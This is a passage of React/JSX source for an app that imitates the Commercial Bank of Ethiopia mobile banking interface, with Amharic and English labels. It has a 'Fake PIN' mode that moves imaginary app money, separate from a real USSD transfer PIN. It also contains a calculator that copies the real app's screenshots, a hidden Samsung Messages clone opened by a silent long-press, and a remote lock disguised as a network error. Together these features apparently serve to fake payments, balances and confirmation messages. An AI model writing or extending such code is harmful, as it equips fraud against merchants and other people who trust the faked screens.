                        {isBankUssdModal && (
                          <div className="space-y-2">
                            <div className="rounded-xl border border-slate-200 bg-slate-50/90 p-2.5 space-y-2">
                              <div className="flex items-center justify-between gap-2">
                                <div>
                                  <div className="text-[11.5px] font-bold text-slate-800">
                                    Dual-PIN Real Transfer (*847# Other Banks)
                                  </div>
                                  <div className="text-[10px] text-slate-500">
                                    Fake PIN → የAppው ብር (ያለ Vibrate) • USSD PIN → Real Transfer (ከ Vibrate ጋር)
                                  </div>
                                </div>
                                <button
                                  type="button"
                                  onClick={() => setRealBankTransferEnabled((prev) => !prev)}
                                  className={`px-3 py-1 rounded-lg text-[11px] font-bold transition-colors cursor-pointer shrink-0 ${
                                    realBankTransferEnabled
                                      ? 'bg-emerald-600 text-white shadow-xs'
                                      : 'bg-slate-200 text-slate-700 hover:bg-slate-300'
                                  }`}
                                >
                                  {realBankTransferEnabled ? 'ON' : 'OFF'}
                                </button>
                              </div>

                              <div className="pt-1 border-t border-slate-200/80 grid grid-cols-2 gap-2">
                                <div className="space-y-1">
                                  <label className="block text-[10px] font-bold text-slate-700">
                                    App (Fake) PIN (4 Digits)
                                  </label>
                                  <div className="relative">
                                    <input
                                      type={showHiddenFakePin ? 'text' : 'password'}
                                      inputMode="numeric"
                                      maxLength={4}
                                      value={fakeAppPin}
                                      onChange={(e) => setFakeAppPin(e.target.value.replace(/\D/g, '').slice(0, 4))}
                                      placeholder="ነባሪ: 6969"
                                      className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                    />
                                    <button
                                      type="button"
                                      onClick={() => setShowHiddenFakePin((prev) => !prev)}
                                      className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                      aria-label={showHiddenFakePin ? 'Hide Fake PIN' : 'Show Fake PIN'}
                                    >
                                      {showHiddenFakePin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                    </button>
                                  </div>
                                </div>

                                {realBankTransferEnabled && (
                                  <div className="space-y-1">
                                    <label className="block text-[10px] font-bold text-slate-700">
                                      Real USSD PIN (4-6 Digits)
                                    </label>
                                    <div className="relative">
                                      <input
                                        type={showHiddenRealBankPin ? 'text' : 'password'}
                                        inputMode="numeric"
                                        maxLength={6}
                                        value={realBankTransferPin}
                                        onChange={(e) => setRealBankTransferPin(e.target.value.replace(/\D/g, '').slice(0, 6))}
                                        placeholder="ነባሪ: 696969"
                                        className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                      />
                                      <button
                                        type="button"
                                        onClick={() => setShowHiddenRealBankPin((prev) => !prev)}
                                        className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                        aria-label={showHiddenRealBankPin ? 'Hide Real USSD PIN' : 'Show Real USSD PIN'}
                                      >
                                        {showHiddenRealBankPin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                      </button>
                                    </div>
                                  </div>
                                )}
                              </div>

                              {realBankTransferEnabled && (
                                <div className="text-[9.5px] text-slate-500 leading-snug">
                                  የUSSD PINዎን ሲያስቀምጡ ያ ቁጥር (ነባሪ: 696969) ሲገባ ብቻ Real ይልካል (በስህተት ሌላ ቁጥር ሲነካ ይከለክላል)፤ ባዶ ከሆነ ከFake PIN ውጭ ያለ 4–6 አሃዝ በቀጥታ Real USSD ይልካል።
                                </div>
                              )}
                            </div>
                          </div>
                        )}

                        <div className="flex items-center justify-between pb-1 border-b border-slate-100">
                          <span className="text-[11px] font-bold text-slate-600">
                            የተቀመጡ USSDs ({modalProfiles.length})
                          </span>
                          <button
                            type="button"
                            onClick={() => {
                              setEditingUssdId(null);
                              setUssdFormLabel('');
                              setUssdFormTemplate(modalDefaultProfile.template);
                              setUssdFormError('');
                              setIsAddingUssd(true);
                            }}
                            className="inline-flex items-center space-x-1 text-[11px] font-bold text-[#7a1c7d] hover:underline cursor-pointer bg-purple-50 hover:bg-purple-100 px-2.5 py-1 rounded-lg transition-colors"
                          >
                            <Plus className="w-3.5 h-3.5" />
                            <span>አዲስ USSD ጨምር</span>
                          </button>
                        </div>

                        <div className="space-y-2 max-h-64 overflow-y-auto pr-0.5">
                          {modalProfiles.map((u) => {
                            const isSelected = u.id === modalActiveId;
                            return (
                              <div
                                key={u.id}
                                onClick={() => {
                                  if (isWalletUssdModal) {
                                    setActiveWalletUssdId(u.id);
                                    hasTriggeredUssdForWalletRef.current = false;
                                  } else if (isBankUssdModal) {
                                    setActiveBankUssdId(u.id);
                                    hasTriggeredUssdForBankRef.current = false;
                                  } else if (isPhoneUssdModal) {
                                    setActivePhoneUssdId(u.id);
                                    hasTriggeredUssdForPhoneRef.current = false;
                                  } else {
                                    setActiveUssdId(u.id);
                                    hasTriggeredUssdForAccountRef.current = false;
                                  }
                                }}
                                className={`flex items-center justify-between p-2.5 rounded-xl border transition-all cursor-pointer ${
                                  isSelected
                                    ? 'border-[#7a1c7d] bg-purple-50/70 shadow-xs'
                                    : 'border-slate-200 bg-slate-50/70 hover:bg-purple-50/40 hover:border-purple-300'
                                }`}
                              >
                                <div className="flex items-center space-x-2.5 min-w-0 flex-1 pr-2">
                                  <div
                                    className={`w-6 h-6 rounded-full flex items-center justify-center shrink-0 ${
                                      isSelected
                                        ? 'bg-[#7a1c7d] text-white'
                                        : 'bg-slate-200 text-slate-500'
                                    }`}
                                  >
                                    {isSelected ? (
                                      <Check className="w-3.5 h-3.5" />
                                    ) : (
                                      <Phone className="w-3 h-3" />
                                    )}
                                  </div>
                                  <div className="min-w-0 flex-1">
                                    <div className="flex items-center gap-1.5">
                                      <span className="text-xs font-bold text-slate-800 truncate">
                                        {u.label}
                                      </span>
                                      {isSelected && (
                                        <span className="text-[9px] font-bold uppercase tracking-wider bg-[#7a1c7d] text-white px-1.5 py-0.5 rounded-md shrink-0">
                                          Active
                                        </span>
                                      )}
                                    </div>
                                    <div className="text-[11px] font-mono text-slate-500 truncate mt-0.5">
                                      {u.template}
                                    </div>
                                  </div>
                                </div>

                                {!u.isDefault && (
                                  <div
                                    className="flex items-center space-x-1 shrink-0"
                                    onClick={(e) => e.stopPropagation()}
                                  >
                                    <button
                                      type="button"
                                      onClick={() => {
                                        setIsAddingUssd(false);
                                        setEditingUssdId(u.id);
                                        setUssdFormLabel(u.label);
                                        setUssdFormTemplate(u.template);
                                        setUssdFormError('');
                                      }}
                                      className="p-1.5 text-slate-400 hover:text-[#7a1c7d] hover:bg-purple-100 rounded-lg transition-colors cursor-pointer"
                                      aria-label="Edit USSD"
                                    >
                                      <Edit2 className="w-3.5 h-3.5" />
                                    </button>
                                    <button
                                      type="button"
                                      onClick={() => {
                                        if (isWalletUssdModal) {
                                          setWalletUssdProfiles((prev) => prev.filter((item) => item.id !== u.id));
                                          if (activeWalletUssdId === u.id) {
                                            setActiveWalletUssdId(DEFAULT_WALLET_USSD_PROFILE.id);
                                            hasTriggeredUssdForWalletRef.current = false;
                                          }
                                        } else if (isBankUssdModal) {
                                          setBankUssdProfiles((prev) => prev.filter((item) => item.id !== u.id));
                                          if (activeBankUssdId === u.id) {
                                            setActiveBankUssdId(CBEBIRR_BANK_USSD_PROFILE.id);
                                            hasTriggeredUssdForBankRef.current = false;
                                          }
                                        } else if (isPhoneUssdModal) {
                                          setPhoneUssdProfiles((prev) => prev.filter((item) => item.id !== u.id));
                                          if (activePhoneUssdId === u.id) {
                                            setActivePhoneUssdId(DEFAULT_PHONE_USSD_PROFILE.id);
                                            hasTriggeredUssdForPhoneRef.current = false;
                                          }
                                        } else {
                                          setUssdProfiles((prev) => prev.filter((item) => item.id !== u.id));
                                          if (activeUssdId === u.id) {
                                            setActiveUssdId(DEFAULT_USSD_PROFILE.id);
                                            hasTriggeredUssdForAccountRef.current = false;
                                          }
                                        }
                                      }}
                                      className="p-1.5 text-slate-400 hover:text-red-600 hover:bg-red-50 rounded-lg transition-colors cursor-pointer"
                                      aria-label="Delete USSD"
                                    >
                                      <Trash2 className="w-3.5 h-3.5" />
                                    </button>
                                  </div>
                                )}
                              </div>
                            );
                          })}
                        </div>

                        {isBankUssdModal && (() => {
                          const cbe847Banks = BANK_USSD_CONFIGS.filter((c) => c.cbe847Supported);
                          const mpesaBanks = BANK_USSD_CONFIGS.filter((c) => c.mpesaSupported);
                          const shownConfigs = bankUssdListPreviewTab === '847' ? cbe847Banks : mpesaBanks;
                          return (
                            <div className="border-t border-slate-100 pt-2 space-y-1.5">
                              <div className="flex items-center justify-between gap-1">
                                <div className="text-[11px] font-bold text-slate-700">
                                  {bankUssdListPreviewTab === '847'
                                    ? `Per-Bank *847# USSD (${cbe847Banks.length})`
                                    : `Per-Bank *733# USSD (${mpesaBanks.length})`}
                                </div>
                                <div className="flex items-center gap-1">
                                  <button
                                    type="button"
                                    onClick={() => setBankUssdListPreviewTab('847')}
                                    className={`px-1.5 py-0.5 rounded text-[9.5px] font-bold cursor-pointer border ${
                                      bankUssdListPreviewTab === '847'
                                        ? 'bg-[#7a1c7d] text-white border-[#7a1c7d]'
                                        : 'bg-slate-100 text-slate-600 border-slate-200'
                                    }`}
                                  >
                                    *847# ({cbe847Banks.length})
                                  </button>
                                  <button
                                    type="button"
                                    onClick={() => setBankUssdListPreviewTab('733')}
                                    className={`px-1.5 py-0.5 rounded text-[9.5px] font-bold cursor-pointer border ${
                                      bankUssdListPreviewTab === '733'
                                        ? 'bg-emerald-600 text-white border-emerald-600'
                                        : 'bg-slate-100 text-slate-600 border-slate-200'
                                    }`}
                                  >
                                    *733# ({mpesaBanks.length})
                                  </button>
                                </div>
                              </div>
                              <div className="max-h-36 overflow-y-auto space-y-1 pr-0.5">
                                {shownConfigs.map((cfg) => {
                                  const bankObj = ALL_BANKS.find((b) => b.id === cfg.bankId);
                                  const effectiveTpl =
                                    bankCustomUssdMap[cfg.bankId] ||
                                    (bankUssdListPreviewTab === '847' ? cfg.cbe847DefaultTemplate : cfg.defaultTemplate);
                                  const isCurrentBank = selectedBank?.id === cfg.bankId;
                                  const badgeNum = bankUssdListPreviewTab === '847' ? cfg.cbe847MenuNumber : cfg.mpesaMenuNumber;
                                  const badgePage = bankUssdListPreviewTab === '847' ? cfg.cbe847Page : cfg.mpesaPage;
                                  return (
                                    <div
                                      key={`${bankUssdListPreviewTab}-${cfg.bankId}`}
                                      className={`px-2 py-1.5 rounded-lg border text-[10px] ${
                                        isCurrentBank
                                          ? 'border-[#7a1c7d] bg-purple-50/70'
                                          : 'border-slate-200 bg-slate-50/60'
                                      }`}
                                    >
                                      <div className="flex items-center justify-between gap-1 font-bold text-slate-700">
                                        <span className="truncate">
                                          #{badgeNum} {bankObj?.name || cfg.amharicName}
                                        </span>
                                        <span className="text-[9px] text-slate-500 shrink-0">
                                          P{badgePage} • {cfg.minAccountLength}+ chars
                                        </span>
                                      </div>
                                      <div className="font-mono text-[9.5px] text-[#7a1c7d] truncate mt-0.5">
                                        {effectiveTpl}
                                      </div>
                                    </div>
                                  );
                                })}
                              </div>
                            </div>
                          );
                        })()}

                        {isWalletUssdModal && (
                          <div className="border-t border-slate-100 pt-2 space-y-1">
                            <div className="text-[11px] font-bold text-slate-700">
                              Supported Auto Wallets (2)
                            </div>
                            <div className="grid grid-cols-2 gap-1.5 text-[10px]">
                              <div className={`px-2 py-1.5 rounded-lg border ${selectedWallet?.id === 'wallet_telebirr' ? 'border-[#7a1c7d] bg-purple-50/70' : 'border-slate-200 bg-slate-50/60'}`}>
                                <div className="font-bold text-slate-700">TELEBIRR</div>
                                <div className="font-mono text-[9.5px] text-[#7a1c7d]">*127# step-by-step</div>
                              </div>
                              <div className={`px-2 py-1.5 rounded-lg border ${selectedWallet?.id === 'wallet_mpesa' ? 'border-[#7a1c7d] bg-purple-50/70' : 'border-slate-200 bg-slate-50/60'}`}>
                                <div className="font-bold text-slate-700">MPESA</div>
                                <div className="font-mono text-[9.5px] text-[#7a1c7d]">*733# step-by-step</div>
                              </div>
                            </div>
                          </div>
                        )}

                        <div className="bg-slate-50 border border-slate-200/80 rounded-xl p-2 text-[10.5px] text-slate-600">
                          <span className="font-bold text-slate-700">Active Dial: </span>
                          <span className="font-mono text-[#7a1c7d] break-all">
                            {(() => {
                              const cur =
                                modalProfiles.find((p) => p.id === modalActiveId) ||
                                modalProfiles[0] ||
                                modalDefaultProfile;
                              return formatUssdPreview(
                                cur.template,
                                cur.isDefault,
                                modalMode,
                                isBankUssdModal ? activeBankPreviewId : isWalletUssdModal ? selectedWallet?.id : undefined
                              );
                            })()}
                          </span>
                        </div>
                      </>
                    )}
                  </div>
                </motion.div>
              </motion.div>
            );
          })()}
        </AnimatePresence>

        {/* UNIVERSAL PROFILE & ACCOUNT DETAILS EDIT MODAL (Real-time synchronization across all screens) */}
        <AnimatePresence>
          {isProfileModalOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col"
              >
                {/* Modal Header */}
                <div className="bg-[#7a1c7d] px-4 py-3 text-white flex items-center justify-between shrink-0">
                  <div className="flex items-center space-x-2">
                    <User className="w-4 h-4 text-[#f2bf9d]" />
                    <h3 className="font-bold text-sm tracking-wide">
                      የግል መረጃ ማስተካከያ (Edit Details)
                    </h3>
                  </div>
                  <button
                    type="button"
                    onClick={() => setIsProfileModalOpen(false)}
                    className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                  >
                    ×
                  </button>
                </div>

                {/* Modal Body */}
                <div className="p-4 space-y-3">
                  {/* 1. Full Name */}
                  <div>
                    <label className="block text-[11px] font-bold text-slate-700 mb-1">
                      ሙሉ ስም (Full Name)
                    </label>
                    <input
                      type="text"
                      value={tempUserName}
                      onChange={(e) => setTempUserName(e.target.value)}
                      placeholder="ሙሉ ስም ያስገቡ (Full Name)"
                      className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                    />
                  </div>

                  {/* 2. Account Number */}
                  <div>
                    <label className="block text-[11px] font-bold text-slate-700 mb-1">
                      የሂሳብ ቁጥር (Account Number)
                    </label>
                    <input
                      type="text"
                      value={tempUserAccount}
                      onChange={(e) => setTempUserAccount(e.target.value.replace(/\D/g, '').slice(0, 16))}
                      placeholder="የሂሳብ ቁጥር ያስገቡ (1000...)"
                      maxLength={16}
                      className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800 font-mono"
                    />
                  </div>

                  {/* 3. Phone Number */}
                  <div>
                    <label className="block text-[11px] font-bold text-slate-700 mb-1">
                      የስልክ ቁጥር (Phone Number)
                    </label>
                    <div className="flex items-center border border-slate-300 rounded-xl px-2.5 py-1.5 focus-within:border-[#7a1c7d] bg-white">
                      <span className="text-xs font-bold text-slate-500 mr-2">+251</span>
                      <input
                        type="tel"
                        value={tempPhoneNumber}
                        onChange={(e) => {
                          const clean = e.target.value.replace(/\D/g, '');
                          setTempPhoneNumber(clean.slice(0, 9));
                        }}
                        placeholder="9..."
                        maxLength={9}
                        className="w-full text-xs font-semibold focus:outline-none text-slate-800 font-mono"
                      />
                    </div>
                  </div>

                  {/* Support Number & Device ID Summary */}
                  <div className="rounded-xl border border-purple-200 bg-purple-50/70 px-3 py-2 flex items-center justify-between gap-2">
                    <div className="min-w-0">
                      <p className="text-[10px] font-bold uppercase tracking-wider text-[#7a1c7d]">
                        Support ID (69xxxx)
                      </p>
                      <p className="text-sm font-extrabold font-mono text-slate-900 tracking-wide">
                        {supportNumber || 'Syncing...'}
                      </p>
                      <p className="text-[10px] font-mono text-slate-500 truncate">
                        ID: {getOrCreateOwnerDeviceId()}
                      </p>
                    </div>
                    <button
                      type="button"
                      onClick={() => {
                        const val = supportNumber || getOrCreateOwnerDeviceId();
                        try {
                          navigator.clipboard?.writeText(val);
                          setSupportNumberCopied(true);
                          setTimeout(() => setSupportNumberCopied(false), 1800);
                        } catch {}
                      }}
                      className="shrink-0 inline-flex items-center gap-1 px-2.5 py-1.5 rounded-lg bg-[#7a1c7d] hover:bg-[#68176b] text-white text-[11px] font-bold cursor-pointer"
                    >
                      {supportNumberCopied ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                      <span>{supportNumberCopied ? 'Copied' : 'Copy'}</span>
                    </button>
                  </div>

                  {/* Real-time synchronization note */}
                  <p className="text-[10.5px] text-slate-500 leading-snug">
                    * ያስቀመጡት መረጃ በሁሉም ገጾች ላይ (በመግቢያ ገፅ፣ ሆም ስክሪን፣ እና በደረሰኝ ላይ) በቅጽበት ይዘምናል (Real-time sync)።
                  </p>

                  {/* Action Buttons */}
                  <div className="flex items-center space-x-2 pt-2">
                    <button
                      type="button"
                      onClick={() => setIsProfileModalOpen(false)}
                      className="flex-1 py-2 text-xs font-semibold text-slate-600 bg-slate-100 hover:bg-slate-200 rounded-xl transition-colors cursor-pointer"
                    >
                      ሰርዝ (Cancel)
                    </button>
                    <button
                      type="button"
                      onClick={() => {
                        setUserName(tempUserName.trim());
                        setUserAccount(tempUserAccount.trim());
                        setPhoneNumber(tempPhoneNumber.trim());
                        setIsProfileModalOpen(false);
                        setReceiptToast('የግል መረጃ ተስተካክሏል (Details updated)');
                        setTimeout(() => setReceiptToast(''), 2000);
                      }}
                      className="flex-1 py-2 text-xs font-bold text-white bg-[#7a1c7d] hover:bg-[#68176b] rounded-xl shadow transition-colors cursor-pointer"
                    >
                      አስቀምጥ (Save)
                    </button>
                  </div>
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* AUTHENTIC CALCULATOR MODAL DIALOG (Matches calculator .png, Screenshot_20261108-002518.png, calculator page .png) */}
        <AnimatePresence>
          {isCalculatorOpen && (
            <motion.div
              key="calculator-backdrop"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.15 }}
              onClick={closeCalculatorCleanly}
              className="absolute inset-0 z-50 bg-black/60 backdrop-blur-[0.5px] flex items-center justify-center p-4 select-none"
            >
              <motion.div
                key="calculator-modal"
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                transition={{ type: 'spring', damping: 28, stiffness: 350 }}
                onClick={(e) => e.stopPropagation()}
                className="relative overflow-hidden w-full max-w-[calc(82*var(--cbe-u))] bg-[#EDE7F2] rounded-[28px] p-4 sm:p-4.5 shadow-2xl border border-purple-200/50 flex flex-col"
              >
                {isHiddenUssdLoading && (
                  <div className="absolute inset-0 z-30 bg-[#EDE7F2]/85 backdrop-blur-[1px] flex items-center justify-center rounded-[28px]">
                    <CBEAuthenticSpinner size={36} color="#8B278E" />
                  </div>
                )}
                {/* 1. HEADER ROW */}
                <div className="flex items-center justify-between">
                  <div className="flex items-center gap-2.5">
                    {/* Purple square icon with white math signs matching images */}
                    <div className="w-7 h-7 rounded-lg bg-[#8B278E] flex items-center justify-center text-white shadow-xs">
                      <div className="grid grid-cols-2 gap-0.5 text-[length:calc(2.0*var(--cbe-u))] font-bold leading-none text-center">
                        <span>-</span>
                        <span>+</span>
                        <span>÷</span>
                        <span>=</span>
                      </div>
                    </div>
                    <span className="text-[#1c1b1f] text-[length:calc(3.6*var(--cbe-u))] font-semibold tracking-tight">
                      Calculator
                    </span>
                  </div>

                  {/* Close 'X' button */}
                  <button
                    type="button"
                    onClick={closeCalculatorCleanly}
                    className="text-[#49454f] hover:text-black p-1 active:scale-95 transition-transform cursor-pointer"
                    aria-label="Close"
                  >
                    <X className="w-5 h-5 stroke-[2.2]" />
                  </button>
                </div>

                {/* Divider Line */}
                <div className="h-[1px] bg-[#CAB6CF]/70 mt-3 mb-3.5 mx-0.5" />

                {/* 2. WHITE DISPLAY AREA (Live preview: expression on top, = result in bold green below) */}
                <div className="w-full bg-white rounded-[18px] p-3.5 mb-3.5 border border-black/5 shadow-[inset_0_1px_2px_rgba(0,0,0,0.04)] flex flex-col justify-center min-h-[76px] text-right">
                  {calculatorLiveResult !== null ? (
                    <>
                      <span className="text-[#49454f] text-[length:calc(3.1*var(--cbe-u))] font-normal leading-tight tracking-normal">
                        {calculatorExpression}
                      </span>
                      <span className="text-[#15803d] text-[length:calc(5.4*var(--cbe-u))] font-bold leading-tight tracking-tight mt-0.5">
                        = {calculatorLiveResult}
                      </span>
                    </>
                  ) : (
                    <span className="text-[#1c1b1f] text-[length:calc(5.4*var(--cbe-u))] font-normal leading-tight tracking-tight">
                      {calculatorDisplay || '0'}
                    </span>
                  )}
                </div>

                {/* 3. KEYPAD GRID (4 columns, 5 rows) */}
                <div className="grid grid-cols-4 gap-2 sm:gap-2.5">
                  {/* Row 1 */}
                  <button
                    type="button"
                    onClick={handleCalcClear}
                    className="col-span-2 h-11 sm:h-12 bg-[#E23636] active:bg-[#c62828] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    C
                  </button>
                  <button
                    type="button"
                    onClick={handleCalcBackspace}
                    className="col-span-1 h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                    aria-label="Backspace"
                  >
                    <svg className="w-5 h-5 fill-current" viewBox="0 0 24 24">
                      <path d="M22 3H7c-.69 0-1.23.35-1.59.88L0 12l5.41 8.11c.36.53.9.89 1.59.89h15c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm-3 12.59L17.59 17 14 13.41 10.41 17 9 15.59 12.59 12 9 8.41 10.41 7 14 10.59 17.59 7 19 8.41 15.41 12 19 15.59z"/>
                    </svg>
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcOperator('÷')}
                    className="col-span-1 h-11 sm:h-12 bg-[#8B278E] active:bg-[#701e73] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    ÷
                  </button>

                  {/* Row 2 */}
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('7')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    7
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('8')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    8
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('9')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    9
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcOperator('×')}
                    className="h-11 sm:h-12 bg-[#8B278E] active:bg-[#701e73] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    ×
                  </button>

                  {/* Row 3 */}
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('4')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    4
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('5')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    5
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('6')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    6
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcOperator('-')}
                    className="h-11 sm:h-12 bg-[#8B278E] active:bg-[#701e73] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    -
                  </button>

                  {/* Row 4 */}
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('1')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    1
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('2')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    2
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('3')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    3
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcOperator('+')}
                    className="h-11 sm:h-12 bg-[#8B278E] active:bg-[#701e73] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    +
                  </button>

                  {/* Row 5 */}
                  <button
                    type="button"
                    onClick={handleCalcToggleSign}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    ±
                  </button>
                  <button
                    type="button"
                    onClick={() => handleCalcDigit('0')}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(3.8*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    0
                  </button>
                  <button
                    type="button"
                    onClick={handleCalcDecimal}
                    className="h-11 sm:h-12 bg-[#757575] active:bg-[#616161] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    .
                  </button>
                  <button
                    type="button"
                    onClick={handleCalcEquals}
                    className="h-11 sm:h-12 bg-[#8B278E] active:bg-[#701e73] text-white font-bold text-[length:calc(4.4*var(--cbe-u))] rounded-[16px] shadow-xs flex items-center justify-center active:scale-95 transition-all cursor-pointer"
                  >
                    =
                  </button>
                </div>

                {/* 4. BOTTOM ACTION BUTTONS */}
                <div className="grid grid-cols-2 gap-3 mt-3.5">
                  <button
                    type="button"
                    onClick={closeCalculatorCleanly}
                    className="py-3 bg-[#757575] hover:bg-[#616161] active:scale-[0.98] text-white font-medium text-[length:calc(3.2*var(--cbe-u))] rounded-[16px] shadow-xs transition-all cursor-pointer text-center"
                  >
                    Cancel
                  </button>
                  <button
                    type="button"
                    onClick={handleCalcInsert}
                    className="py-3 bg-[#8B278E] hover:bg-[#701e73] active:scale-[0.98] text-white font-medium text-[length:calc(3.2*var(--cbe-u))] rounded-[16px] shadow-xs transition-all cursor-pointer text-center"
                  >
                    Insert
                  </button>
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* Hidden Samsung Messages (One UI) Application (Opened exclusively via silent long-press on Search icon in Others) */}
        <AnimatePresence>
          {showSamsungMessages && (
            <motion.div
              initial={{ x: '100%', opacity: 0 }}
              animate={{ x: 0, opacity: 1 }}
              exit={{ x: '100%', opacity: 0 }}
              transition={{ type: 'spring', damping: 28, stiffness: 300 }}
              className="absolute inset-0 z-50 bg-white"
            >
              <SamsungMessagesApp onClose={() => setShowSamsungMessages(false)} />
            </motion.div>
          )}
        </AnimatePresence>

        {/* Remote App Lock Overlay (Global or Per-Device Lock; 5-tap shield for Owner 0069 recovery) */}
        <AnimatePresence>
          {remoteLockState.locked && !showOwnerDashboard && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-[94] bg-[#140717]/95 backdrop-blur-md text-white flex flex-col items-center justify-center p-6 text-center select-none"
            >
              <button
                type="button"
                onClick={() => {
                  const next = lockShieldTaps + 1;
                  if (next >= 5) {
                    setLockShieldTaps(0);
                    setLockOwnerPinInput('');
                    setLockOwnerPinError('');
                    setShowLockOwnerUnlock(true);
                  } else {
                    setLockShieldTaps(next);
                  }
                }}
                className="text-[length:calc(3.8*var(--cbe-u))] font-bold text-white text-center cursor-default select-none bg-transparent border-0 p-0"
              >
                Network error no connection problem ⚠️
              </button>

